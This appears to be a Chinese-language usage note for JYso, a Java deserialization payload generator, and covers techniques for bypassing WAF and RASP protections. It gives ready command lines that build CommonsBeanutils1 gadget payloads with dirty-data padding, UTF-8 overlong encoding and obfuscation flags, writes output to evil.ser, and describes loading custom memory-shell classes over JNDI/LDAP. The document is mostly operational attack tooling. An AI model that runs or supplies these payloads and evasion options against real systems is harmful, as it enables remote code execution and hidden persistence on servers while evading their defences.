# 绕过与备注

## WAF 绕过

### 脏数据

- `-dt <type>`
  - `1`：随机 Hashable Collections
  - `2`：LinkedList 嵌套
  - `3`：插入 `TC_RESET`
- `-dl <n>`：长度或嵌套层数

示例：

```bash
java -jar JYso-<version>.jar -y -g CommonsBeanutils1 -p 'EX-MS-TEXMSFromThread' -dt 1 -dl 50000
```

### UTF-8 overlong

```bash
java -jar JYso-<version>.jar -y -g CommonsBeanutils1 -p 'EX-MS-TEXMSFromThread' -utf
```

## RASP 绕过

- `-o`：使用更隐蔽的反射 / native 方案绕过对 `Runtime`、`URLClassLoader` 等点位的 hook
- wiki 说明当前实现支持动态混淆类名，不带 `qi4l` 关键字

## 推荐组合

```bash
java -jar JYso-<version>.jar -y -g <payload> -p '<command>' -dt 1 -dl 50000 -o -i -f evil.ser
```

## 已删模块备注

- 原 `JAVA RCE Echo` 模块已删除
- 原 `Java Mem Shell` 模块已删除

保留的只是“自定义 class 装载”思路：

- JNDI：`ldap://127.0.0.1:1389/ELProcessor/M-LF-Echo.class`
- ysoserial：`java -jar JYso-<version>.jar -y -g <Gadget> -p 'LF-~/.JYso/memshell.class'`

因此处理这类需求时，不要假设仓库还内置模板；应先确认 class 文件来源，再决定通过 `LF-`、BCEL、LDAP 或 RMI 承载。
